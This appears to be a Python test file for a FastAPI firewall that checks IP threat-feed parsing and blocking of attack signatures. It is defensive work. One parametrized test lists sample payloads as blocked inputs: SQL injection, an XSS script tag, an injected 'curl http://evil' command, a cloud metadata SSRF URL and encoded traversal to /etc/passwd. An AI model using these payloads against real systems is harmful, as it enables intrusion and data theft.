"""Reputação de IP e assinaturas de ataque da firewall."""
import ipaddress

import httpx
import pytest
from fastapi import FastAPI, Request
from fastapi.testclient import TestClient

from src.app import threat_feeds
from src.app.firewall import FirewallMiddleware, attack_signature
from src.app.threat_feeds import IPRangeSet, ThreatFeeds, parse_feed

FIREHOL = """\
# comentário
0.0.0.0/8
10.0.0.0/8
127.0.0.0/8
1.10.16.0/20
203.0.113.0/24
2.0.0.0/4
"""
SPAMHAUS = "1.19.0.0/16 ; SBL434604\n; fim\n"
ET = "45.95.147.10\n"


def test_parse_feed_skips_comments_bogons_and_huge_networks():
    nets = {str(n) for n in parse_feed(FIREHOL + SPAMHAUS)}
    assert "1.10.16.0/20" in nets and "1.19.0.0/16" in nets
    # Redes privadas/reservadas cortariam o tráfego interno; /4 bloquearia meia Internet.
    assert not nets & {"0.0.0.0/8", "10.0.0.0/8", "127.0.0.0/8", "2.0.0.0/4"}
    # 203.0.113.0/24 é documentação (não global): também fica de fora.
    assert "203.0.113.0/24" not in nets


def test_range_set_lookup_merges_ranges():
    rs = IPRangeSet([ipaddress.ip_network(n) for n in ("1.10.16.0/20", "1.10.32.0/20", "2001:db8::/32")])
    assert rs.contains_ip("1.10.16.1") and rs.contains_ip("1.10.47.255")
    assert not rs.contains_ip("1.10.48.0")
    assert not rs.contains_ip("8.8.8.8")
    assert not rs.contains_ip("não é ip")


def _transport(responses: dict[str, httpx.Response]) -> httpx.MockTransport:
    return httpx.MockTransport(lambda req: responses.get(str(req.url), httpx.Response(404)))


@pytest.mark.asyncio
async def test_refresh_loads_every_feed():
    urls = list(threat_feeds.FEEDS.values())
    client = httpx.AsyncClient(transport=_transport({
        urls[0]: httpx.Response(200, text=FIREHOL),
        urls[1]: httpx.Response(200, text=SPAMHAUS),
        urls[2]: httpx.Response(200, text=ET),
    }))
    feeds = ThreatFeeds()
    await feeds.refresh(client)
    assert feeds.errors == []
    assert feeds.ranges.contains_ip("1.19.2.3") and feeds.ranges.contains_ip("45.95.147.10")
    assert not feeds.ranges.contains_ip("45.95.147.11")
    assert set(feeds.sources) == set(threat_feeds.FEEDS)


@pytest.mark.asyncio
async def test_failed_refresh_keeps_last_good_list():
    urls = list(threat_feeds.FEEDS.values())
    feeds = ThreatFeeds()
    await feeds.refresh(httpx.AsyncClient(transport=_transport({urls[1]: httpx.Response(200, text=SPAMHAUS)})))
    assert feeds.ranges.contains_ip("1.19.0.1")
    await feeds.refresh(httpx.AsyncClient(transport=_transport({})))
    assert feeds.ranges.contains_ip("1.19.0.1")
    assert len(feeds.errors) == 3


@pytest.mark.asyncio
async def test_oversized_feed_is_rejected(monkeypatch):
    monkeypatch.setattr(threat_feeds, "MAX_FEED_BYTES", 10)
    urls = list(threat_feeds.FEEDS.values())
    feeds = ThreatFeeds()
    await feeds.refresh(httpx.AsyncClient(transport=_transport({urls[1]: httpx.Response(200, text=SPAMHAUS)})))
    assert not feeds.ranges.contains_ip("1.19.0.1")
    assert any("ValueError" in e for e in feeds.errors)


def test_feeds_off_by_default_outside_production(monkeypatch):
    monkeypatch.delenv("FIREWALL_THREAT_FEEDS", raising=False)
    monkeypatch.setenv("ENV", "development")
    assert threat_feeds.enabled() is False
    monkeypatch.setenv("ENV", "production")
    assert threat_feeds.enabled() is True
    monkeypatch.setenv("FIREWALL_THREAT_FEEDS", "off")
    assert threat_feeds.enabled() is False


def _client(feeds: ThreatFeeds | None = None, ip: str = "8.8.4.4") -> TestClient:
    app = FastAPI()

    @app.get("/api/dns/lookup")
    def lookup(name: str = ""):
        return {"name": name}

    @app.post("/api/assistant/messages")
    async def assistant(request: Request):
        return {"size": len(await request.body())}

    app.add_middleware(FirewallMiddleware, feeds=feeds or ThreatFeeds())
    return TestClient(app, client=(ip, 50000))


def test_listed_network_is_blocked():
    feeds = ThreatFeeds()
    feeds.ranges.replace(parse_feed(SPAMHAUS))
    assert _client(feeds, ip="1.19.7.7").get("/api/dns/lookup").status_code == 403
    assert _client(feeds, ip="8.8.4.4").get("/api/dns/lookup").status_code == 200


@pytest.mark.parametrize(
    "query",
    [
        "name=x' or '1'='1",
        "name=1 UNION SELECT password FROM users",
        "name=<script>alert(1)</script>",
        "name=x;curl http://evil",
        "name=http://169.254.169.254/latest/meta-data",
        "name=..%2F..%2Fetc%2Fpasswd",
    ],
)
def test_attack_in_query_is_blocked(query):
    assert _client().get(f"/api/dns/lookup?{query}").status_code == 403


def test_normal_queries_pass():
    c = _client()
    for name in ("lusorbe.pt", "exemplo.com", "café.pt", "a-b.c"):
        assert c.get("/api/dns/lookup", params={"name": name}).status_code == 200


def test_scanner_user_agent_is_blocked():
    assert _client().get("/api/dns/lookup", headers={"User-Agent": "sqlmap/1.8"}).status_code == 403


def test_body_is_not_inspected():
    # O assistente recebe legitimamente perguntas sobre SQL e código.
    body = b'{"text": "explica: SELECT * FROM users WHERE 1=1 UNION SELECT; <script>"}'
    assert _client().post("/api/assistant/messages", content=body).status_code == 200


def test_signature_helper():
    assert attack_signature("/api/x", "", "Mozilla/5.0") is None
    assert attack_signature("/api/x", "q=sleep(5)", "") == "injeção SQL"
